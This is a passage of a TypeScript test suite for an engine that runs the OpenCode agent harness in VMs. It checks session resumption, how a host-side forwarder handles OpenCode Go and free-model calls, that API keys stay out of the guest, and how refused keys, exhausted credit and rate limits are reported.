  assert.equal(first.run.env.XDG_DATA_HOME, "/scratch/session/opencode");
  assert.equal(first.run.env.XDG_STATE_HOME, "/scratch/opencode/state");
  assert.doesNotMatch(first.run.command.join(" "), /--session/);
  assert.deepEqual(readdirSync(c.folder), ["session"]);
  assert.ok(existsSync(c.database));

  await e.restart();
  assert.equal((await e.call("harness.choose", { harness: "opencode", model: "stand-in/other", effort: "high", typed: true })).ok, true);
  assert.deepEqual((await c.send("What is my name?")).outcome, { kind: "done" });
  assert.deepEqual((await c.send("And what did I ask last?")).outcome, { kind: "done" });
  const session = /--session (ses_[A-Za-z0-9]{26})/.exec(e.starter.runs[1].run.command.join(" "))?.[1];
  assert.ok(session, e.starter.runs[1].run.command.join(" "));
  assert.match(e.starter.runs[2].run.command.join(" "), new RegExp(`--session ${session}`));
  assert.match(e.starter.runs[1].run.command.join(" "), /--model openrouter\/stand-in\/other#high/);
  const calls = chatCalls(e);
  assert.deepEqual(calls.map((call) => said(call.body).length), [1, 2, 3], "each call carries what the person said before");
  assert.deepEqual(said(calls[1].body).slice(0, 1), ["My name is Ada."]);
  assert.deepEqual([calls[1].body.model, calls[1].body.reasoning], ["stand-in/other", { effort: "high" }]);
  assert.deepEqual(data(await e.call("conversation.get", { id: c.id })).messages.map((m: any) => m.outcome), [{ kind: "done" }, { kind: "done" }, { kind: "done" }]);
});

test("a conversation on OpenCode whose session folder is gone says so in a sentence before its agent VM, and starts no new session", async (t) => {
  const e = await withOpenCode(t);
  const c = await talk(e);
  await c.send("My name is Ada.");
  rmSync(path.join(c.folder, "session"), { recursive: true, force: true });
  assert.deepEqual((await c.send("What is my name?")).outcome, GONE);
  assert.deepEqual((await c.send("Hello?")).outcome, GONE, "and so for every later message");
  assert.equal(e.starter.runs.length, 1, "no agent VM after the first");
  assert.equal(chatCalls(e).length, 1);
});

test("a conversation on OpenCode whose database no longer holds its session: its first model call is refused, the run ends in the sentence, and later messages say so before their VM", async (t) => {
  const e = await withOpenCode(t);
  const c = await talk(e);
  await c.send("My name is Ada.");
  writeFileSync(c.database, "{}");
  assert.deepEqual((await c.send("What is my name?")).outcome, GONE);
  assert.equal(chatCalls(e).length, 1, "nothing of the second message reached the vendor");
  assert.equal(existsSync(path.join(c.folder, "session", "opencode")), false, "the session's files went");
  assert.deepEqual((await c.send("Hello?")).outcome, GONE);
  assert.equal(e.starter.runs.length, 2, "no agent VM for the third");
});

test("a conversation on OpenCode whose message was cut off by a restart resumes with what that message had kept", async (t) => {
  const e = await withOpenCode(t);
  const c = await talk(e);
  await c.send("My name is Ada.");
  e.starter.script = [{ hang: true }];
  const cut = data(await e.call("conversation.send", { id: c.id, text: "Plan my week." }));
  await until(() => readFileSync(c.database, "utf8").includes("Plan my week."), "the second message's session");
  await e.stop();
  await e.starter.stopAll();
  await e.start();
  assert.deepEqual(data(await e.call("run.get", { id: cut.run })).run.outcome, { kind: "cut off by a restart", of: "engine" });
  e.starter.script = [{ turn: "answer" }];
  assert.deepEqual((await c.send("Plan my week, please.")).outcome, { kind: "done" });
  assert.deepEqual(said(chatCalls(e).at(-1)!.body).slice(0, 3), ["My name is Ada.", "Plan my week.", "answer"]);
});

const GO_SHAPES = [
  { shape: "chat completions", model: "kimi-k3", path: GO_PATHS.chat, other: "/go/messages", tools: [{ tools: [{ type: "function", function: { name: "f" } }, { type: "web_search" }] }, { web_search_options: {} }] },
  { shape: "responses", model: "gpt-6-luna", path: GO_PATHS.responses, other: "/go/messages", tools: [{ tools: [{ type: "web_search" }] }, { tools: [{ type: "function", name: "f" }, { type: "mcp", server_url: "https://example.org/mcp" }] }] },
  { shape: "Anthropic messages", model: "minimax-m3", path: GO_PATHS.messages, other: "/go/chat/completions", tools: [{ tools: [{ type: "web_search_20250305", name: "web_search" }] }, { mcp_servers: [{ type: "url", url: "https://example.org/mcp", name: "x" }] }] },
] as const;

for (const go of GO_SHAPES) {
  test(`an agent run on OpenCode Go's ${go.shape} reads through both engines' tools, the key put on in that shape's header on the host only`, async (t) => {
    const e = await withOpenCode(t, AGENT_TASK, { model: go.model }, "go");
    e.starter.script = [
      { tool: "connection-engine", name: "run_read", arguments: NEWEST },
      { tool: "assistant-engine", name: "set_result", arguments: { markdown: "Three mails." } },
      { turn: "Done." },
    ];
    assert.deepEqual(await e.command("task", "run", "morning"), { ok: true, output: 'The run of "morning" is done. Its result: result "morning"' });
    const [run] = e.starter.runs;
    assert.deepEqual(run.run.command.slice(-2), ["--model", `opencode-go/${go.model}`]);
    const env = run.run.env;
    assert.match(env.OPENCODE_GO_KEY, /^oc_sk_/, "a stand-in of the key's own form");
    assert.notEqual(env.OPENCODE_GO_KEY, e.key);
    for (const name of ["OPENCODE_API_KEY", "OPENROUTER_API_KEY"]) assert.equal(env[name], undefined, `${name} never enters the VM`);
    const settings = JSON.parse(run.files["/project/opencode.json"]);
    assert.deepEqual(settings.providers, { "opencode-go": { settings: { baseURL: "http://127.0.0.1:8317/go", apiKey: "{env:OPENCODE_GO_KEY}" }, models: { [go.model]: { name: go.model } } } });
    assert.deepEqual(settings.policies.slice(0, 2), [{ action: "provider.use", resource: "*", effect: "deny" }, { action: "provider.use", resource: "opencode-go", effect: "allow" }]);

    const calls = e.vendor.calls;
    assert.deepEqual(calls.map((c) => [c.path, c.signedIn, c.body.model]), [[go.path, true, go.model], [go.path, true, go.model], [go.path, true, go.model]]);
    const secret = e.key.slice(-24);
    const seen = [JSON.stringify(run.run), JSON.stringify(run.files), JSON.stringify(run.links), JSON.stringify(run.events), (await e.command("log")).output, e.operatorLog.join("\n")];
    for (const text of seen) assert.ok(!text.includes(secret), "the real key is nowhere in the run");
    assert.deepEqual(readdirSync(path.join(e.home, "runs")), [], "the run's folder is gone");
    assert.match(await e.lastRun(), new RegExp(`\\n  operations: newest-mails on ${MAIL} \\(verified\\), set_result \\(answered\\)\\n[^]*\\n  model: ${go.model}\\n  turns: 3\\n  result: set\\n  outcome: done$`));
  });

  test(`the forwarder holds a run on OpenCode Go's ${go.shape} to its model and its own tools, drops a Google key header, and counts its calls`, async (t) => {
    const e = await withOpenCode(t, { ...AGENT_TASK, limits: { turns: 2 } }, { model: go.model }, "go");
    e.starter.script = [
      { model: "fine", headers: { "x-goog-api-key": "held-by-the-guest" } },
      ...go.tools.map((body) => ({ model: "x", body })),
      { model: "x", body: { model: "another-model" } },
      { model: "x", body: { model: `${go.model}:free` } },
      { model: "x", path: go.other },
      { model: "x", standIn: false },
      { model: "x", standIn: false, headers: { authorization: "Bearer held-by-the-guest", "x-api-key": "held-by-the-guest" } },
      { model: "2" },
      { model: "3" },
      { model: "4" },
    ];
    await e.command("task", "run", "morning");
    assert.deepEqual(steps(e.starter.runs[0]).map((s) => s.status), [200, 403, 403, 403, 403, 401, 401, 401, 200, 200, 402]);
    const calls = e.vendor.calls;
    assert.deepEqual(calls.map((c) => [c.path, c.signedIn]), [[go.path, true], [go.path, true], [go.path, true]], "only the calls that passed reached Go, each with the real key");
    for (const c of calls) assert.ok(!c.headerNames.includes("x-goog-api-key"), "a Google key header never goes on");
    for (const c of calls) assert.ok(!(go.path === GO_PATHS.messages ? c.headerNames.includes("authorization") : c.headerNames.includes("x-api-key")), "the key in its shape's header only");
  });
}

test("a run on a model of OpenCode Go that speaks Google's API ends in a sentence, and nothing reaches Go", async (t) => {
  const e = await withOpenCode(t, AGENT_TASK, { model: "gemini-4-argon" }, "go");
  e.starter.script = [{ turn: "Hello." }];
  assert.deepEqual(await e.command("task", "run", "morning"), { ok: false, output: `The run of "morning" ended: model not passed.` });
  assert.deepEqual(e.vendor.calls, []);
});

test("a call in Google's shape from the guest's shell ends a run on OpenCode Go in the same sentence, its key header never passed on", async (t) => {
  const e = await withOpenCode(t, AGENT_TASK, { model: "kimi-k3" }, "go");
  e.starter.script = [{ model: "x", shape: "google" }, { model: "x", path: "/go/interactions" }, { turn: "Done." }];
  assert.deepEqual(await e.command("task", "run", "morning"), { ok: false, output: `The run of "morning" ended: model not passed.` });
  assert.deepEqual(e.vendor.calls, []);
});

for (const go of [GO_SHAPES[0], GO_SHAPES[2]]) {
  test(`a run on OpenCode Go's ${go.shape} with an OpenCode account: the guest holds a stand-in key, the access token goes on as a bearer on the host, as OpenCode sends an account's`, async (t) => {
    const e = await withOpenCode(t, AGENT_TASK, { model: go.model }, "go account");
    e.starter.script = [{ turn: "Done." }];
    await e.command("task", "run", "morning");
    const [run] = e.starter.runs;
    assert.match(run!.run.env.OPENCODE_GO_KEY, /^oc_sk_/, "a stand-in key, so OpenCode in the run never knows it is an account");
    for (const name of ["OPENCODE_API_KEY", "OPENROUTER_API_KEY"]) assert.equal(run!.run.env[name], undefined);
    const calls = e.vendor.calls.filter((c) => c.path === go.path);
    assert.ok(calls.length > 0 && calls.every((c) => c.signedIn), "each call carried the account's access token");
    for (const c of calls) assert.ok(c.headerNames.includes("authorization") && !c.headerNames.includes("x-api-key"), "as a bearer only, on every shape");
    const seen = [JSON.stringify(run!.run), JSON.stringify(run!.files), JSON.stringify(run!.events), (await e.command("log")).output, e.operatorLog.join("\n")];
    for (const text of seen) assert.ok(!text.includes(e.key.slice(-24)), "the access token is nowhere in the run");
  });
}

test("a call the forwarder itself refuses with 403, which OpenCode reads as a refused key, ends the run as a harness error, not as a refused key", async (t) => {
  const e = await withOpenCode(t);
  e.starter.script = [{ turn: "Hello.", body: { model: "another/model" } }];
  assert.deepEqual(await e.command("task", "run", "morning"), { ok: false, output: 'The run of "morning" ended: harness error.' });
  assert.equal(e.vendor.calls.length, 0, "nothing reached the vendor");
});

test("a 403 of Go's after a call the forwarder refused earlier is still Go's: a refused key", async (t) => {
  const e = await withOpenCode(t, AGENT_TASK, { model: "minimax-m3" }, "go");
  e.starter.script = [{ list: "/elsewhere" }, { turn: "Hello." }];
  e.vendor.chatReply = () => ({ status: 403, body: { type: "error", error: { type: "EntitlementError", message: "OpenCode Go subscription required." } } });
  assert.deepEqual(await e.command("task", "run", "morning"), { ok: false, output: 'The run of "morning" ended: key refused (harness opencode; provider OpenCode Go).' });
  assert.deepEqual(steps(e.starter.runs[0]).map((s) => s.status), [403], "the forwarder refused the first itself");
});

test("an OpenCode account Go refuses on a model call ends the run in plain words, as a refused key: not run again at once, the sign-in left as it is; the operator's line names what the engine assumed", async (t) => {
  const e = await withOpenCode(t, AGENT_TASK, { model: "minimax-m3" }, "go account");
  e.starter.script = [{ turn: "Hello." }];
  e.vendor.chatReply = () => ({ status: 401, body: { type: "error", error: { type: "AuthError", message: "Invalid token." } } });
  assert.deepEqual(await e.command("task", "run", "morning"), { ok: false, output: 'The run of "morning" ended: key refused (harness opencode; provider OpenCode Go).' });
  assert.ok(e.operatorLog.some((l) => /ended on a refused model call with its OpenCode account: the account has no OpenCode Go, or the token's lifetime, or the header it goes in on this model's API/.test(l)));
  const status = ((await e.call("sign-in.status", {})) as { data: { signIns: any[] } }).data.signIns.find((x) => x.harness === "opencode");
  assert.equal(status.state, "present", "a refused call never marks the sign-in: the forwarder's own refusal reads the same");
  e.clock.advance(60_000);
  await new Promise((resolve) => setTimeout(resolve, 50));
  assert.equal(e.starter.runs.length, 1, "not run again by itself");
});

test("a key OpenCode Go refuses, or one without credit, ends the run in plain words that name Go", async (t) => {
  const e = await withOpenCode(t, AGENT_TASK, { model: "minimax-m3" }, "go");
  e.starter.script = [{ turn: "Hello." }];
  e.vendor.chatReply = () => ({ status: 401, body: { type: "error", error: { type: "AuthError", message: "Invalid API key." } } });
  assert.deepEqual(await e.command("task", "run", "morning"), { ok: false, output: 'The run of "morning" ended: key refused (harness opencode; provider OpenCode Go).' });
  e.vendor.chatReply = () => ({ status: 402, body: { type: "error", error: { type: "CreditsError", message: "No credit." } } });
  e.clock.advance(60_000);
  assert.deepEqual(await e.command("task", "run", "morning"), { ok: false, output: 'The run of "morning" ended: no credit (harness opencode; provider OpenCode Go).' });
});

test("a used-up OpenCode Go subscription waits as the other providers' limits do: the run waits for the limit, the scheduled runs meanwhile start no agent VM, and a plain rate limit is no used-up limit", async (t) => {
  const e = await withOpenCode(t, AGENT_TASK, { model: "minimax-m3" }, "go account");
  e.starter.script = [{ model: "1" }, { model: "2" }];
  e.vendor.chatReply = () => ({ status: 429, body: { type: "error", error: { type: "RateLimitError", message: "Slow down." } }, headers: { "retry-after": "5" } });
  assert.doesNotMatch((await e.command("task", "run", "morning")).output, /waiting for limit/);
  e.vendor.chatReply = () => ({ status: 429, body: { type: "error", error: { type: "SubscriptionUsageLimitError", message: "Subscription quota exceeded." } }, headers: { "retry-after": "7200" } });
  e.clock.advance(60_000);
  assert.match((await e.command("task", "run", "morning")).output, /ended: waiting for limit \(until /);
  assert.deepEqual(steps(e.starter.runs[1]).map((s) => s.status), [402, 402], "OpenCode gets the engine's 402, which it does not retry, and the second call never reached Go");
  const vms = e.starter.runs.length;
  e.clock.advance(3_600_000);
  assert.match((await e.command("task", "run", "morning")).output, /waiting for limit/);
  assert.equal(e.starter.runs.length, vms, "no agent VM while the subscription is used up");
});

test("a key for another provider taken in during a run is not put on the run's calls: they go on only with a key for the run's provider", async (t) => {
  const e = await withOpenCode(t);
  const goKey = e.vendor.goKey();
  e.vendor.chatReply = () => {
    writeFileSync(path.join(e.home, "sign-in-opencode.json"), JSON.stringify({ provider: "go", key: goKey }));
    return "ready";
  };
  e.starter.script = [{ model: "1" }, { model: "2" }];
  await e.command("task", "run", "morning");
  assert.deepEqual(steps(e.starter.runs[0]).map((s) => s.status), [200, 401]);
  assert.equal(chatCalls(e).length, 1, "OpenRouter never got the key for Go");
});

const data = (answer: { ok: boolean; data?: any }) => {
  assert.equal(answer.ok, true, JSON.stringify(answer));
  return answer.data;
};

test("a conversation on OpenCode has ask_question as the other harnesses do: the question goes in the conversation, the recommended choice first", async (t) => {
  const e = await withOpenCode(t);
  const c = await talk(e);
  e.starter.script = [{ tool: "assistant-engine", name: "ask_question", arguments: { question: "Which train?", choices: ["The 8:05", "The 8:35"], recommended: 2 } }, { turn: "answer" }];
  assert.deepEqual((await c.send("When does my train go?")).outcome, { kind: "done" });
  const [message] = data(await e.call("conversation.get", { id: c.id })).messages;
  assert.deepEqual(message.parts.filter((p: any) => p.part.kind === "question").map((p: any) => p.part), [{ kind: "question", question: "Which train?", choices: ["The 8:35", "The 8:05"], recommended: true }]);
});

test("a task on OpenCode without a model waits for one to be chosen; a pin with its own model does not", async (t) => {
  const o = await withOpenCode(t, AGENT_TASK, {});
  const waiting = async () => (data(await o.call("task.list")).tasks as Array<{ name: string; waiting: unknown }>).find((x) => x.name === "morning")!.waiting;
  assert.deepEqual(await waiting(), { for: "assistant" }, "no model chosen for OpenCode");
  data(await o.call("task.pin", { name: "morning", pin: { harness: "opencode", model: MODEL } }));
  assert.equal(await waiting(), null, "its pin's own model runs it");
});

test("a key its provider's list refuses (HTTP 401) is refused: its status says so and its tasks hold, until a new key is taken in (UX-01, 2 December 2026)", async (t) => {
  const e = await withOpenCode(t, { ...AGENT_TASK, when: { rrule: "FREQ=DAILY;BYHOUR=9;BYMINUTE=0", timeZone: "UTC" } });
  const status = async () => ((await e.call("sign-in.status", {})) as { data: { signIns: any[] } }).data.signIns.find((x) => x.harness === "opencode");
  e.vendor.lists.openrouter = 401;
  assert.match(data(await e.call("models.list", { harness: "opencode" })).note, /HTTP 401/);
  assert.deepEqual([(await status()).state, (await status()).kind], ["refused", "key"]);
  e.clock.advance(24 * 3600_000);
  await new Promise((resolve) => setTimeout(resolve, 50));
  assert.equal(e.starter.runs.length, 0);
  e.vendor.lists.openrouter = 503;
  assert.equal(data(await e.call("sign-in.take", { harness: "opencode", signIn: { provider: "openrouter", key: e.vendor.chatKey() } })).kind, "key");
  await e.call("models.list", { harness: "opencode" });
  assert.equal((await status()).state, "present");
});

async function withFreeOpenCode(t: TestContext, model?: string) {
  const e = await testEngine(t);
  const ce = e.connectionEngine;
  ce.accounts.push(account(MAIL, "webmail", "test mailbox"), account(REDDIT, "reddit", "u/tester"));
  ce.operations.push(read("webmail", "newest-mails", [MAIL]), read("reddit", "subreddit-top", [REDDIT]));
  ce.answerRead = ({ operation }) => ({ outcome: "verified", output: { said: `CONTENT-${operation}` } });
  await e.listed();
  if (model !== undefined) assert.equal((await e.call("harness.choose", { harness: "opencode", model, typed: true })).ok, true);
  await e.useHarness("opencode");
  const taskFile = path.join(e.home, "task.json");
  writeFileSync(taskFile, JSON.stringify(AGENT_TASK));
  assert.equal((await e.command("task", "add", taskFile)).ok, true);
  return e;
}
const freeCalls = (e: { vendor: { calls: Array<{ path: string }> } }) => e.vendor.calls.filter((c) => c.path === FREE_CHAT_PATH);

test("without a key OpenCode's list is its own free models, from OpenCode's public list asked on the host without a key, its preferred ones first; unread, the free models it had", async (t) => {
  const e = await testEngine(t);
  assert.deepEqual(data(await e.call("models.list", { harness: "opencode" })), {
    harness: "opencode", from: "the vendor", note: null,
    models: [
      { model: "big-pickle", label: "Big Pickle", efforts: [], defaultEffort: null, newest: false },
      { model: "iceman-free", label: "Iceman Free", efforts: [], defaultEffort: null, newest: false },
    ],
  });
  const [call] = e.vendor.calls.filter((c) => c.path === OPENCODE_LISTS.free);
  assert.equal(call.method, "GET");
  assert.ok(!call.headerNames.includes("authorization") && !call.headerNames.includes("x-api-key"), "without a key");
  assert.equal(e.starter.runs.length, 0, "no agent VM");
  assert.equal(data(await e.call("sign-in.status")).signIns[2].state, "none", "no sign-in is shown");

  e.vendor.lists.free = 503;
  e.clock.advance(3_600_001);
  const unread = data(await e.call("models.list", { harness: "opencode" }));
  assert.deepEqual([unread.from, unread.note], ["the driver", "OpenCode's list of free models could not be read. These are the free models it had on 7 December 2026."]);
  assert.equal(unread.models[0].model, "big-pickle", "its first free model first");
  assert.equal(unread.models.length, 10);
});

test("without a key OpenCode cannot run until a model is chosen, then can, on its free models; the key take refuses the free provider", async (t) => {
  const e = await testEngine(t, { introduction: false });
  const state = (s: any) => ({ canRun: s.canRun, why: s.why });
  assert.deepEqual(state(data(await e.call("default.get")).harnesses.opencode), { canRun: false, why: "no model" });
  data(await e.call("harness.choose", { harness: "opencode", model: "big-pickle", typed: true }));
  assert.deepEqual(state(data(await e.call("default.get")).harnesses.opencode), { canRun: true, why: null });
  const file = path.join(e.home, "free.json");
  writeFileSync(file, JSON.stringify({ provider: "free", key: "public" }));
  assert.deepEqual(await e.command("sign-in", "take", "opencode", file), { ok: false, output: 'harness sign-in invalid (harness opencode; detail a key for OpenRouter or OpenCode Go, not for "free")' });
});

test("an agent run on OpenCode without a key goes to its free models: provider opencode in its settings, a stand-in in its own variable, the key everyone uses put on at the forwarder", async (t) => {
  const e = await withFreeOpenCode(t, "big-pickle");
  e.starter.script = [
    { tool: "connection-engine", name: "run_read", arguments: NEWEST },
    { tool: "assistant-engine", name: "set_result", arguments: { markdown: "Three mails." } },
    { turn: "Done." },
  ];
  assert.deepEqual(await e.command("task", "run", "morning"), { ok: true, output: 'The run of "morning" is done. Its result: result "morning"' });
  const [run] = e.starter.runs;
  assert.deepEqual(run.run.command.slice(-2), ["--model", "opencode/big-pickle"]);
  const env = run.run.env;
  assert.equal(env.OPENCODE_DISABLE_FREE_MODELS, undefined);
  assert.equal(env.OPENCODE_API_KEY, undefined, "never the variable that wakes OpenCode's Console");
  assert.ok(env.OPENCODE_FREE_KEY && env.OPENCODE_FREE_KEY !== "public", "a stand-in");
  const settings = JSON.parse(run.files["/project/opencode.json"]);
  assert.deepEqual(settings.providers, { opencode: { settings: { baseURL: "http://127.0.0.1:8317/free", apiKey: "{env:OPENCODE_FREE_KEY}" }, models: { "big-pickle": { name: "big-pickle" } } } });
  assert.deepEqual(settings.policies.slice(0, 2), [{ action: "provider.use", resource: "*", effect: "deny" }, { action: "provider.use", resource: "opencode", effect: "allow" }]);
  assert.doesNotMatch(run.files["/project/AGENTS.md"], /OpenCode|cost money/, "free models: no harness's name and no cost");
  const calls = freeCalls(e);
  assert.equal(calls.length, 3, "every call at the free models' chat address");
  assert.ok(calls.every((c: any) => c.body.model === "big-pickle"));
  assert.equal(e.vendor.calls.filter((c) => c.path === CHAT_PATH).length, 0);
});

test("the forwarder holds a run on OpenCode's free models to its one model, function tools and its chat address; a call without the stand-in gets nothing", async (t) => {
  const e = await withFreeOpenCode(t, "big-pickle");
  e.starter.script = [
    { model: "fine" },
    { model: "x", body: { model: "iceman-free" } },
    { model: "x", body: { web_search_options: {} } },
    { model: "x", standIn: false },
    { turn: "Done." },
  ];
  assert.equal((await e.command("task", "run", "morning")).ok, true);
  assert.deepEqual(steps(e.starter.runs[0]).map((s) => s.status), [200, 403, 403, 401]);
  assert.equal(freeCalls(e).length, 2);
});

test("a model OpenCode's free models refuse ends the run in a sentence that says to choose another or add a key", async (t) => {
  const e = await withFreeOpenCode(t, "not-free");
  e.starter.script = [{ turn: "Hello." }];
  e.vendor.chatReply = () => ({ status: 401, body: { error: { type: "AuthError", message: "Model not available on the free tier" } } });
  assert.deepEqual(await e.command("task", "run", "morning"), { ok: false, output: `The run of "morning" ended: failed (detail OpenCode's free models refused this run. Choose another of its free models for OpenCode in Settings, or add a key there).` });
});

test("an OpenRouter free model runs as a model of its own, its calls passed on; another variant after a colon, or a free id without its author, is refused before an agent VM", async (t) => {
  const e = await withOpenCode(t, AGENT_TASK, { model: `${MODEL}:free` });
  e.starter.script = [{ model: "x", body: { model: MODEL } }, { turn: "Done." }];
  assert.equal((await e.command("task", "run", "morning")).ok, true);
  assert.equal(e.starter.runs[0].run.command.at(-1), `openrouter/${MODEL}:free`);
  assert.deepEqual(steps(e.starter.runs[0]).map((s) => s.status), [403], "the model without :free is another model");
  assert.deepEqual(chatCalls(e).map((c) => c.body.model), [`${MODEL}:free`]);
  for (const model of [`${MODEL}:nitro`, `${MODEL}:free:online`, "stand-in:free", `${MODEL}:FREE`]) {
    e.clock.advance(60_000);
    assert.equal((await e.call("harness.choose", { harness: "opencode", model, typed: true })).ok, true);
    assert.deepEqual(await e.command("task", "run", "morning"), { ok: false, output: `The run of "morning" ended: failed (detail OpenCode runs a model by its own name, without a variant after a colon: not "${model}").` });
  }
  assert.equal(e.starter.runs.length, 1);
});
